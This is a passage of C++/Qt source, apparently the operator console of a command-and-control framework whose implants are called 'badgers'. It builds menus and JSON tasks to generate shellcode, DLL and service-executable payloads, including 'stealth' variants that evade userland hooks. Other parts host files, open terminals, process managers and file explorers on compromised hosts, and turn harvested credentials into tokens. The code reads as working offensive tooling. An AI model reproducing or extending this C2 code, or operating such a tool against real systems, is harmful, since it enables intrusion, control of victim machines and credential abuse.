    case 12: filename = arch ? QString::fromUtf8("badger_x64_min_wait.bin") : QString::fromUtf8("badger_x86_min_wait.bin"); break;
    case 13: filename = arch ? QString::fromUtf8("badger_x64_min_stealth_rtl.bin") : QString::fromUtf8("badger_x86_min_stealth_rtl.bin"); break;
    case 14: filename = arch ? QString::fromUtf8("badger_x64_min_stealth_wait.bin") : QString::fromUtf8("badger_x86_min_stealth_wait.bin"); break;
    case 15: filename = arch ? QString::fromUtf8("badger_x64_net_rtl.bin") : QString::fromUtf8("badger_x86_net_rtl.bin"); break;
    case 16: filename = arch ? QString::fromUtf8("badger_x64_net_wait.bin") : QString::fromUtf8("badger_x86_net_wait.bin"); break;
    case 17: filename = arch ? QString::fromUtf8("badger_x64_net_stealth_rtl.bin") : QString::fromUtf8("badger_x86_net_stealth_rtl.bin"); break;
    case 18: filename = arch ? QString::fromUtf8("badger_x64_net_stealth_wait.bin") : QString::fromUtf8("badger_x86_net_stealth_wait.bin"); break;
    default: break;
    }
    QString name;
    GetFileName dlg(&name, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    if (!name.isEmpty())
        filename = name;
    const QString dir = QFileDialog::getExistingDirectory(
        this, QString::fromUtf8("Save to folder"), ccLastDir(this),
        QFileDialog::DontUseNativeDialog);
    if (dir.isEmpty())
        return;
    ccSetLastDir(this, dir);
    const QString path = dir + QString::fromUtf8("/") + filename;
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 36);
    o.insert(QString::fromUtf8("payload_type"), payloadType);
    o.insert(QString::fromUtf8("payload_config_name"), listenerName);
    o.insert(QString::fromUtf8("save_path"), path);
    o.insert(QString::fromUtf8("svc_name"), svcName);
    o.insert(QString::fromUtf8("svc_desc"), svcDesc);
    o.insert(QString::fromUtf8("payload_arch"), arch);
    if (dnsType != -1)
        o.insert(QString::fromUtf8("dns_type"), dnsType);
    sendWMessage(o);
}

// ---------------------------------------------------------------------------
// Listener context menu and listener actions
// ---------------------------------------------------------------------------

void ControlCentrev2::listener_edit(int row) {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 28);
    o.insert(QString::fromUtf8("listener_name"), ccCell(ui->tableWidget_listener, row, 0));
    sendWMessage(o);
}

void ControlCentrev2::listener_stop(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    StopListener dlg(name, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 7);
    o.insert(QString::fromUtf8("listener"), name);
    sendWMessage(o);
}

void ControlCentrev2::listener_botnet_view(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 12);
    o.insert(QString::fromUtf8("listener"), name);
    o.insert(QString::fromUtf8("path"), path);
    sendWMessage(o);
}

void ControlCentrev2::listener_bulk_query(int row) {
    const QString listener = ccCell(ui->tableWidget_listener, row, 0);
    BulkQuery *dlg = new BulkQuery();
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setProperty("_help_map_ptr", property("_help_map"));
    dlg->setProperty("_ws", property("_ws"));
    dlg->setProperty("_listener", listener);
    dlg->show();
}

void ControlCentrev2::listener_hostfile(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    HostFile *dlg = new HostFile(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setProperty("_listener_name", name);
    dlg->setLastSavedDirectory(ccLastDir(this));
    if (dlg->exec() == QDialog::Accepted) {
        const QJsonObject result = dlg->property("_hostfile_result").toJsonObject();
        if (!result.isEmpty()) {
            QJsonObject o;
            o.insert(QString::fromUtf8("task"), 9);
            o.insert(QString::fromUtf8("listener_uri"), result);
            sendWMessage(o);
        }
    }
}

void ControlCentrev2::listener_killSwitch(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    KillSwitch dlg(this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    if (!dlg.property("_kill_switch_confirmed").toBool())
        return;
    QJsonObject blk;
    blk.insert(QString::fromUtf8("listener"), name);
    blk.insert(QString::fromUtf8("cmd"), QString::fromUtf8("exit_process"));
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 18);
    o.insert(QString::fromUtf8("blkconfig"), blk);
    sendWMessage(o);
}

void ControlCentrev2::listener_start_webhook(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    WebHooks dlg(this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    QJsonObject result = dlg.property("_webhook_result").toJsonObject();
    if (result.isEmpty())
        return;
    result.insert(QString::fromUtf8("listener"), name);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 45);
    o.insert(QString::fromUtf8("webhook"), result);
    sendWMessage(o);
}

void ControlCentrev2::listener_stop_webhook(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    QJsonObject wh;
    wh.insert(QString::fromUtf8("listener"), name);
    wh.insert(QString::fromUtf8("stop"), true);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 45);
    o.insert(QString::fromUtf8("webhook"), wh);
    sendWMessage(o);
}

void ControlCentrev2::listener_changeauth(int row) {
    const QString name = ccCell(ui->tableWidget_listener, row, 0);
    SetBdgrCreds *dlg = new SetBdgrCreds(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    QJsonObject result;
    dlg->setProperty("_listener", name);
    dlg->setProperty("_js_object", QVariant::fromValue<void *>(&result));
    if (dlg->exec() == QDialog::Accepted) {
        if (result.isEmpty())
            result = dlg->property("_result_object").toJsonObject();
        if (!result.isEmpty()) {
            QJsonObject o;
            o.insert(QString::fromUtf8("task"), 21);
            o.insert(QString::fromUtf8("set"), result);
            sendWMessage(o);
        }
    }
}

void ControlCentrev2::enable_stager(int row) {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 40);
    o.insert(QString::fromUtf8("build"), false);
    o.insert(QString::fromUtf8("listener_name"), ccCell(ui->tableWidget_listener, row, 0));
    sendWMessage(o);
}

void ControlCentrev2::disable_stager(int row) {
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 41);
    o.insert(QString::fromUtf8("listener_name"), ccCell(ui->tableWidget_listener, row, 0));
    o.insert(QString::fromUtf8("remove"), true);
    sendWMessage(o);
}

void ControlCentrev2::listenerContextMenu(QPoint const &pos) {
    QList<int> selected = ccSelectedRows(ui->tableWidget_listener);
    if (selected.isEmpty())
        return;
    const int row = selected.first();
    QMenu *menu = new QMenu(this);
    menu->setAttribute(Qt::WA_DeleteOnClose);

    auto add = [&](const QString &text, const QString &icon, auto fn) {
        QAction *a = menu->addAction(text);
        if (!icon.isEmpty())
            a->setIcon(QIcon(icon));
        connect(a, &QAction::triggered, this, fn);
        return a;
    };
    add(QString::fromUtf8("Edit Listener"), QString::fromUtf8(":/icons/edit.png"),
        [this, row]() { listener_edit(row); });
    add(QString::fromUtf8("Stop Listener"), QString::fromUtf8(":/icons/stop_comms.png"),
        [this, row]() { listener_stop(row); });
    add(QString::fromUtf8("View Authentication"), QString::fromUtf8(":/icons/set_auth.png"),
        [this]() { show_badger_auth_clicked(); });
    add(QString::fromUtf8("Change Authentication"), QString::fromUtf8(":/icons/set_auth.png"),
        [this, row]() { listener_changeauth(row); });
    add(QString::fromUtf8("Host File"), QString::fromUtf8(":/icons/host_file.png"),
        [this, row]() { listener_hostfile(row); });

    QMenu *stageMenu = menu->addMenu(QIcon(QString::fromUtf8(":/icons/stager.png")),
                                     QString::fromUtf8("Stage"));
    QAction *en = stageMenu->addAction(QIcon(QString::fromUtf8(":/icons/run.png")),
                                       QString::fromUtf8("Enable Staging"));
    connect(en, &QAction::triggered, this, [this, row]() { enable_stager(row); });
    QAction *dis = stageMenu->addAction(QIcon(QString::fromUtf8(":/icons/stop_comms.png")),
                                        QString::fromUtf8("Disable Staging"));
    connect(dis, &QAction::triggered, this, [this, row]() { disable_stager(row); });

    QMenu *zeroMenu = stageMenu->addMenu(QIcon(QString::fromUtf8(":/icons/wrench.png")),
                                         QString::fromUtf8("Stage Zero (bin)"));
    QMenu *x64Stage = zeroMenu->addMenu(QIcon(QString::fromUtf8(":/icons/single_bullet.png")),
                                        QString::fromUtf8("x64 Stage"));
    QAction *x64rtl = x64Stage->addAction(QString::fromUtf8("Exit Method: RtlExitUserThread"));
    x64rtl->setIcon(QIcon(QString::fromUtf8(":/icons/single_bullet.png")));
    connect(x64rtl, &QAction::triggered, this, [this, row]() {
        build_stage(row, QString::fromUtf8("x64"), QString::fromUtf8("rtl"));
    });
    QAction *x64wait = x64Stage->addAction(QString::fromUtf8("Exit Method: WaitForSingleObject"));
    x64wait->setIcon(QIcon(QString::fromUtf8(":/icons/single_bullet.png")));
    connect(x64wait, &QAction::triggered, this, [this, row]() {
        build_stage(row, QString::fromUtf8("x64"), QString::fromUtf8("wait"));
    });
    QMenu *x86Stage = zeroMenu->addMenu(QIcon(QString::fromUtf8(":/icons/single_bullet.png")),
                                        QString::fromUtf8("x86 Stage"));
    QAction *x86rtl = x86Stage->addAction(QString::fromUtf8("Exit Method: RtlExitUserThread"));
    x86rtl->setIcon(QIcon(QString::fromUtf8(":/icons/single_bullet.png")));
    connect(x86rtl, &QAction::triggered, this, [this, row]() {
        build_stage(row, QString::fromUtf8("x86"), QString::fromUtf8("rtl"));
    });
    QAction *x86wait = x86Stage->addAction(QString::fromUtf8("Exit Method: WaitForSingleObject"));
    x86wait->setIcon(QIcon(QString::fromUtf8(":/icons/single_bullet.png")));
    connect(x86wait, &QAction::triggered, this, [this, row]() {
        build_stage(row, QString::fromUtf8("x86"), QString::fromUtf8("wait"));
    });

    QMenu *stageless = stageMenu->addMenu(QIcon(QString::fromUtf8(":/icons/bullets.png")),
                                          QString::fromUtf8("Stageless"));
    struct PayloadEntry { const char *label; int type; };
    const PayloadEntry baseEntries[] = {
        {"Shellcode (bin): RtlExitUserThread", 1},
        {"Shellcode (bin): WaitForSingleObject", 2},
        {"Shellcode (min-bin): RtlExitUserThread", 11},
        {"Shellcode (min-bin): WaitForSingleObject", 12},
        {"Shellcode (net-bin): RtlExitUserThread", 15},
        {"Shellcode (net-bin): WaitForSingleObject", 16},
        {"DLL", 4},
        {"Service Executable", 5}
    };
    auto fillPayloadMenu = [&](QMenu *m, const QList<QPair<QString, int> > &entries, int arch) {
        for (const auto &e : entries) {
            QAction *a = m->addAction(e.first);
            const int type = e.second;
            connect(a, &QAction::triggered, this, [this, row, type, arch]() {
                listener_payload_generator(row, type, arch);
            });
        }
    };
    QList<QPair<QString, int> > x64etw, x64stealth, x86list;
    for (const auto &e : baseEntries)
        x64etw.append(qMakePair(QString::fromUtf8(e.label), e.type));
    x64stealth << qMakePair(QString::fromUtf8("Shellcode (bin): RtlExitUserThread"), 8)
               << qMakePair(QString::fromUtf8("Shellcode (bin): WaitForSingleObject"), 9)
               << qMakePair(QString::fromUtf8("Shellcode (min-bin): RtlExitUserThread"), 13)
               << qMakePair(QString::fromUtf8("Shellcode (min-bin): WaitForSingleObject"), 14)
               << qMakePair(QString::fromUtf8("Shellcode (net-bin): RtlExitUserThread"), 17)
               << qMakePair(QString::fromUtf8("Shellcode (net-bin): WaitForSingleObject"), 18)
               << qMakePair(QString::fromUtf8("Service Executable"), 10);
    for (const auto &e : baseEntries)
        x86list.append(qMakePair(QString::fromUtf8(e.label), e.type));
    QMenu *m64etw = stageless->addMenu(QIcon(QString::fromUtf8(":/icons/64arch.png")),
                                       QString::fromUtf8("x64 Arch (ETW/Kernel Only)"));
    fillPayloadMenu(m64etw, x64etw, 1);
    QMenu *m64st = stageless->addMenu(QIcon(QString::fromUtf8(":/icons/64arch.png")),
                                      QString::fromUtf8("x64 Arch (Stealth/Userland Hooks)"));
    fillPayloadMenu(m64st, x64stealth, 1);
    QMenu *m86 = stageless->addMenu(QIcon(QString::fromUtf8(":/icons/32arch.png")),
                                    QString::fromUtf8("x86 Arch"));
    fillPayloadMenu(m86, x86list, 0);

    add(QString::fromUtf8("Riot Control"), QString::fromUtf8(":/icons/terminal.png"),
        [this, row]() { listener_botnet_view(row); });
    add(QString::fromUtf8("Export Pivot Graph (html)"), QString::fromUtf8(":/icons/graph.png"),
        [this, row]() { listener_bulk_query(row); });
    add(QString::fromUtf8("Activate KillSwitch"), QString::fromUtf8(":/icons/terminate.png"),
        [this, row]() { listener_killSwitch(row); });
    QMenu *wh = menu->addMenu(QIcon(QString::fromUtf8(":/icons/webhook.png")),
                              QString::fromUtf8("Webhook"));
    QAction *whEn = wh->addAction(QString::fromUtf8("Enable"));
    connect(whEn, &QAction::triggered, this, [this, row]() { listener_start_webhook(row); });
    QAction *whDis = wh->addAction(QString::fromUtf8("Disable"));
    connect(whDis, &QAction::triggered, this, [this, row]() { listener_stop_webhook(row); });

    menu->popup(ui->tableWidget_listener->viewport()->mapToGlobal(pos));
}

// ---------------------------------------------------------------------------
// Badger context menu and badger actions
// ---------------------------------------------------------------------------

void ControlCentrev2::badger_clickscript(QList<int> rows) {
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 43);
    o.insert(QString::fromUtf8("type"), QString::fromUtf8("get"));
    o.insert(QString::fromUtf8("badger_list"), arr);
    sendWMessage(o);
}

void ControlCentrev2::badger_switch_profile(QList<int> rows) {
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 31);
    o.insert(QString::fromUtf8("edit"), false);
    o.insert(QString::fromUtf8("bgrlist"), arr);
    sendWMessage(o);
}

void ControlCentrev2::badger_sentinel(QList<int> rows) {
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    LoadLDAPSentinel *page = new LoadLDAPSentinel();
    page->setAttribute(Qt::WA_DeleteOnClose);
    page->setProperty("_badger_ids", ids);
    page->setProperty("_ws", property("_ws"));
    const int idx = ui->tabWidget->addTab(page, QString::fromUtf8("Ldap Sentinel"));
    QTabBar *bar = ui->tabWidget->tabBar();
    QPushButton *btn = new QPushButton(page);
    btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
    btn->setFixedSize(20, 20);
    bar->setTabButton(idx, QTabBar::RightSide, btn);
    QSignalMapper *mapper = new QSignalMapper(this);
    connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
    mapper->setMapping(btn, page);
    connect(mapper, SIGNAL(mapped(QWidget *)), this, SLOT(closeWidgetbyIndex(QWidget *)));
    ui->tabWidget->setCurrentWidget(page);
}

void ControlCentrev2::badger_clear_q(QList<int> rows) {
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids) {
        QJsonObject bgr;
        bgr.insert(QString::fromUtf8("badger"), id);
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 20);
        o.insert(QString::fromUtf8("bgr_rst"), bgr);
        sendWMessage(o);
    }
}

void ControlCentrev2::badger_exitthread(QList<int> rows) {
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        ccBadgerCommand(this, id, QString::fromUtf8("exit_thread"));
}

void ControlCentrev2::badger_exitprocess(QList<int> rows) {
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        ccBadgerCommand(this, id, QString::fromUtf8("exit_process"));
}

void ControlCentrev2::badger_markdead(QList<int> rows) {
    QTableWidget *table = ui->tableWidget_badger;
    QJsonObject badgers = property("_badgers").toJsonObject();
    QMutex *mutex = ccMutex(this);
    for (int row : rows) {
        const QString id = ccCell(table, row, 4);
        {
            QMutexLocker locker(mutex);
            QJsonObject o = badgers.value(id).toObject();
            o.insert(QString::fromUtf8("dead"), true);
            badgers.insert(id, o);
        }
        ItemDelegatePaint *delegate = new ItemDelegatePaint(nullptr);
        delegate->setBadgerDeadColor(true);
        table->setItemDelegateForRow(row, delegate);
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 44);
        o.insert(QString::fromUtf8("mark_dead"), id);
        sendWMessage(o);
    }
    setProperty("_badgers", badgers);
    hideDeadBadgers();
}

void ControlCentrev2::badger_resetcolor(QList<int> rows) {
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 50);
    o.insert(QString::fromUtf8("text_color"), QString::fromUtf8("NA"));
    o.insert(QString::fromUtf8("bg_color"), QString::fromUtf8("NA"));
    o.insert(QString::fromUtf8("bgr_list"), arr);
    sendWMessage(o);
}

void ControlCentrev2::creds_delete(QList<int> rows) {
    for (int row : rows) {
        QJsonObject cred;
        cred.insert(QString::fromUtf8("creduser"), ccCell(ui->tableWidget_creds, row, 0));
        cred.insert(QString::fromUtf8("credpass"), ccCell(ui->tableWidget_creds, row, 1));
        cred.insert(QString::fromUtf8("creddomain"), ccCell(ui->tableWidget_creds, row, 2));
        cred.insert(QString::fromUtf8("crednote"), ccCell(ui->tableWidget_creds, row, 3));
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 14);
        o.insert(QString::fromUtf8("del_creds"), cred);
        sendWMessage(o);
    }
}

void ControlCentrev2::badger_textcolor(QList<int> rows) {
    const QColor color = QColorDialog::getColor(Qt::white, this);
    if (!color.isValid())
        return;
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 50);
    o.insert(QString::fromUtf8("text_color"), color.name());
    o.insert(QString::fromUtf8("bgr_list"), arr);
    sendWMessage(o);
}

void ControlCentrev2::badger_backgroundcolor(QList<int> rows) {
    const QColor color = QColorDialog::getColor(Qt::black, this);
    if (!color.isValid())
        return;
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 50);
    o.insert(QString::fromUtf8("bg_color"), color.name());
    o.insert(QString::fromUtf8("bgr_list"), arr);
    sendWMessage(o);
}

void ControlCentrev2::badger_load(QList<int> rows, int mode) {
    QTableWidget *table = ui->tableWidget_badger;
    QMutex *mutex = ccMutex(this);
    QMap<QString, QDockWidget *> *docks = ccDocks(this);
    for (int row : rows) {
        const QString bid = ccCell(table, row, 4);
        const QString arch = ccCell(table, row, 13);
        const QString host = ccCell(table, row, 5);
        const QString btype = ccCell(table, row, 16);
        const QString pid = ccCell(table, row, 9);
        const QString title = QString::fromUtf8(" ") + arch + QString::fromUtf8(" | ") + pid
                              + QString::fromUtf8("@") + bid + QString::fromUtf8(" | ")
                              + host + QString::fromUtf8(" | ") + btype;
        QMap<QString, BadgerHelpManager> *src = ccHelpMap(this, "_help_map");
        if (btype.contains(QString::fromUtf8("min")))
            src = ccHelpMap(this, "_help_map_min");
        else if (btype.contains(QString::fromUtf8("net")))
            src = ccHelpMap(this, "_help_map_net");

        const QString address = property("_address").toString();
        const QString user = property("_user").toString();
        const QString token = property("_token").toString();
        if (mode == 2) {
            BadgerTerminal *term = new BadgerTerminal();
            term->setAttribute(Qt::WA_DeleteOnClose);
            term->setProperty("_url", address);
            term->setProperty("_user", user);
            term->setProperty("_token", token);
            term->setProperty("_badger", bid);
            term->setProperty("_help_map", QVariant::fromValue<void *>(
                                  new QMap<QString, BadgerHelpManager>(*src)));
            term->setProperty("_mutex", QVariant::fromValue<void *>(new QMutex()));
            term->setProperty("_docks", property("_docks"));
            term->ws_badgerConn();
            term->setWindowTitle(title);
            term->show();
            continue;
        }
        {
            QMutexLocker locker(mutex);
            if (docks->contains(title)) {
                if (QDockWidget *existing = docks->value(title)) {
                    existing->show();
                    existing->raise();
                }
                continue;
            }
        }
        QDockWidget *dock = new QDockWidget(this);
        dock->setAttribute(Qt::WA_DeleteOnClose);
        BadgerTerminal *term = new BadgerTerminal();
        term->setAttribute(Qt::WA_DeleteOnClose);
        term->setProperty("_url", address);
        term->setProperty("_user", user);
        term->setProperty("_token", token);
        term->setProperty("_badger", bid);
        term->setProperty("_help_map", QVariant::fromValue<void *>(
                              new QMap<QString, BadgerHelpManager>(*src)));
        term->setProperty("_mutex", QVariant::fromValue<void *>(new QMutex()));
        term->setProperty("_docks", property("_docks"));
        term->ws_badgerConn();
        dock->setFeatures(QDockWidget::DockWidgetClosable | QDockWidget::DockWidgetMovable);
        dock->setWidget(term);
        dock->setWindowTitle(title);
        qobject_cast<QMainWindow *>(dock->parentWidget());
        tabifyDockWidget(ui->dockWidget, dock);
        if (mode != 0)
            addDockWidget(Qt::BottomDockWidgetArea, dock);
        docks->insert(title, dock);
        dock->show();
        dock->raise();
    }
}

void ControlCentrev2::badger_process_manager(QList<int> rows) {
    QTableWidget *table = ui->tableWidget_badger;
    QMutex *mutex = ccMutex(this);
    QMap<QString, QDockWidget *> *docks = ccDocks(this);
    for (int row : rows) {
        const QString bid = ccCell(table, row, 4);
        const QString title = QString::fromUtf8("Processes [") + bid + QString::fromUtf8("]");
        {
            QMutexLocker locker(mutex);
            if (docks->contains(title)) {
                if (QDockWidget *existing = docks->value(title)) {
                    existing->show();
                    existing->raise();
                }
                continue;
            }
        }
        QDockWidget *dock = new QDockWidget(this);
        dock->setAttribute(Qt::WA_DeleteOnClose);
        ProcessManager *pm = new ProcessManager();
        pm->setProperty("_ws", property("_ws"));
        pm->setProperty("_address", property("_address"));
        pm->setProperty("_url", property("_address"));
        pm->setProperty("_user", property("_user"));
        pm->setProperty("_token", property("_token"));
        pm->setProperty("_badger", bid);
        pm->setProperty("_docks", property("_docks"));
        pm->setProperty("_mutex", property("_mutex"));
        const QString token = property("_token").toString();
        pm->setProperty("_prefix", QString::fromUtf8("pstree ") + token.left(token.length() / 2));
        dock->setFeatures(QDockWidget::DockWidgetClosable | QDockWidget::DockWidgetMovable);
        dock->setWidget(pm);
        dock->setWindowTitle(title);
        tabifyDockWidget(ui->dockWidget, dock);
        docks->insert(title, dock);
        dock->show();
        dock->raise();
        pm->startPrimaryWorker();
    }
}

void ControlCentrev2::badger_file_explorer(QList<int> rows) {
    QTableWidget *table = ui->tableWidget_badger;
    QMutex *mutex = ccMutex(this);
    QMap<QString, QDockWidget *> *docks = ccDocks(this);
    for (int row : rows) {
        const QString bid = ccCell(table, row, 4);
        const QString title = QString::fromUtf8("File Explorer [") + bid + QString::fromUtf8("]");
        {
            QMutexLocker locker(mutex);
            if (docks->contains(title)) {
                if (QDockWidget *existing = docks->value(title)) {
                    existing->show();
                    existing->raise();
                }
                continue;
            }
        }
        QDockWidget *dock = new QDockWidget(this);
        dock->setAttribute(Qt::WA_DeleteOnClose);
        LsFileExplorer *ls = new LsFileExplorer();
        ls->setProperty("_ws", property("_ws"));
        ls->setProperty("_address", property("_address"));
        ls->setProperty("_url", property("_address"));
        ls->setProperty("_user", property("_user"));
        ls->setProperty("_token", property("_token"));
        ls->setProperty("_badger", bid);
        ls->setProperty("_docks", property("_docks"));
        ls->setProperty("_mutex", property("_mutex"));
        const QString token = property("_token").toString();
        ls->setProperty("_prefix", QString::fromUtf8("lstree ") + token.left(token.length() / 2)
                                     + QString::fromUtf8(" "));
        ls->setLastSavedDirectory(ccLastDir(this));
        dock->setFeatures(QDockWidget::DockWidgetClosable | QDockWidget::DockWidgetMovable);
        dock->setWidget(ls);
        dock->setWindowTitle(title);
        tabifyDockWidget(ui->dockWidget, dock);
        docks->insert(title, dock);
        dock->show();
        dock->raise();
        ls->ws_badgerConn();
    }
}

void ControlCentrev2::badger_export(QList<int> rows) {
    BadgerDataExporter dlg(this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    const QVariantList fields = dlg.property("_export_fields").toList();
    if (fields.isEmpty())
        return;
    QString csv;
    const int cols = ui->tableWidget_badger->columnCount();
    for (const QVariant &v : fields) {
        const int c = v.toInt();
        if (c < 0 || c >= cols)
            continue;
        QTableWidgetItem *h = ui->tableWidget_badger->horizontalHeaderItem(c);
        csv += (h ? h->text() : QString()) + QString::fromUtf8(",");
    }
    csv += QString::fromUtf8("\n");
    for (int r = 0; r < rows.size(); ++r) {
        const int row = rows.at(r);
        for (const QVariant &v : fields) {
            const int c = v.toInt();
            if (c < 0 || c >= cols)
                continue;
            csv += ccCell(ui->tableWidget_badger, row, c) + QString::fromUtf8(",");
        }
        csv += QString::fromUtf8("\n");
    }
    if (csv.isEmpty())
        return;
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::WriteOnly)) {
        ccShowMessage(this, QString::fromUtf8("Error"), QString::fromUtf8("Unable to open file"));
        return;
    }
    QTextStream out(&file);
    out << csv;
    file.flush();
    file.close();
    ccShowCopyMessage(this, QString::fromUtf8("Saved"),
                      QString::fromUtf8("File saved to "), path);
}

void ControlCentrev2::badger_remove(QList<int> rows) {
    BadgerDeleteConfirmatinon dlg(this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() != QDialog::Accepted)
        return;
    QJsonArray arr;
    const QStringList ids = ccBadgerIds(ui->tableWidget_badger, rows);
    for (const QString &id : ids)
        arr.append(id);
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 59);
    o.insert(QString::fromUtf8("bgr_list"), arr);
    sendWMessage(o);
}

void ControlCentrev2::creds_maketoken(QList<int> rows) {
    if (rows.isEmpty())
        return;
    const int credRow = rows.first();
    const QString user = ccCell(ui->tableWidget_creds, credRow, 0);
    const QString pass = ccCell(ui->tableWidget_creds, credRow, 1);
    const QString domain = ccCell(ui->tableWidget_creds, credRow, 2);
    QStringList bids;
    for (int r = 0; r < ui->tableWidget_badger->rowCount(); ++r)
        bids.append(ccCell(ui->tableWidget_badger, r, 4));
    CredToMakeToken *dlg = new CredToMakeToken(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setProperty("_bids", bids);
    dlg->setProperty("_user", user);
    dlg->setProperty("_pass", pass);
    dlg->setProperty("_domain", domain);
    if (dlg->exec() == QDialog::Accepted) {
        const QString bid = dlg->property("_badger_id").toString();
        const QString cmd = dlg->property("_command").toString();
        if (!bid.isEmpty() && !cmd.isEmpty())
            ccBadgerCommand(this, bid, cmd);
    }
}

void ControlCentrev2::credentialContextMenu(QPoint const &pos) {
    ui->tableWidget_creds->blockSignals(true);
    const QList<int> rows = ccSelectedRows(ui->tableWidget_creds);
    ui->tableWidget_creds->blockSignals(false);
    if (rows.isEmpty())
        return;
    QMenu *menu = new QMenu(this);
    menu->setAttribute(Qt::WA_DeleteOnClose);
    QAction *aMake = menu->addAction(QIcon(QString::fromUtf8(":/icons/token.png")),
                                     QString::fromUtf8("Make Token"));
    connect(aMake, &QAction::triggered, this, [this, rows]() { creds_maketoken(rows); });
    QAction *aDel = menu->addAction(QIcon(QString::fromUtf8(":/icons/trash.png")),
                                    QString::fromUtf8("Delete"));
    connect(aDel, &QAction::triggered, this, [this, rows]() { creds_delete(rows); });
    menu->popup(ui->tableWidget_creds->viewport()->mapToGlobal(pos));
}

void ControlCentrev2::badgerContextMenu(QPoint const &pos) {
    ui->tableWidget_badger->blockSignals(true);
    const QList<int> rows = ccSelectedRows(ui->tableWidget_badger);
    if (rows.isEmpty()) {
        ui->tableWidget_badger->blockSignals(false);
        return;
    }
    QMenu *menu = new QMenu(this);
    menu->setAttribute(Qt::WA_DeleteOnClose);
    auto add = [&](const QString &text, const QString &icon, auto fn) {
        QAction *a = menu->addAction(text);
        if (!icon.isEmpty())
            a->setIcon(QIcon(icon));
        connect(a, &QAction::triggered, this, fn);
        return a;
    };
    add(QString::fromUtf8("Load"), QString::fromUtf8(":/icons/terminal.png"),
        [this, rows]() { badger_load(rows, 0); });
    add(QString::fromUtf8("Load Adjacent Tab"), QString::fromUtf8(":/icons/newtab.png"),
        [this, rows]() { badger_load(rows, 1); });
    add(QString::fromUtf8("Load New Window"), QString::fromUtf8(":/icons/newwindow.png"),
        [this, rows]() { badger_load(rows, 2); });
    add(QString::fromUtf8("Clear Cmd-Q"), QString::fromUtf8(":/icons/clean.png"),
        [this, rows]() { badger_clear_q(rows); });
    menu->addSeparator();
    QMenu *arsenal = menu->addMenu(QIcon(QString::fromUtf8(":/icons/aim.png")),
                                   QString::fromUtf8("Arsenal"));
    QAction *aSent = arsenal->addAction(QIcon(QString::fromUtf8(":/icons/windows.png")),
                                        QString::fromUtf8("LDAP Sentinel"));
    connect(aSent, &QAction::triggered, this, [this, rows]() { badger_sentinel(rows); });
    QAction *aSwitch = arsenal->addAction(QIcon(QString::fromUtf8(":/icons/wrench.png")),
                                          QString::fromUtf8("Switch Profile"));
    connect(aSwitch, &QAction::triggered, this, [this, rows]() { badger_switch_profile(rows); });
    QAction *aProc = arsenal->addAction(QIcon(QString::fromUtf8(":/icons/process_manager.png")),
                                        QString::fromUtf8("Process Manager"));
    connect(aProc, &QAction::triggered, this, [this, rows]() { badger_process_manager(rows); });
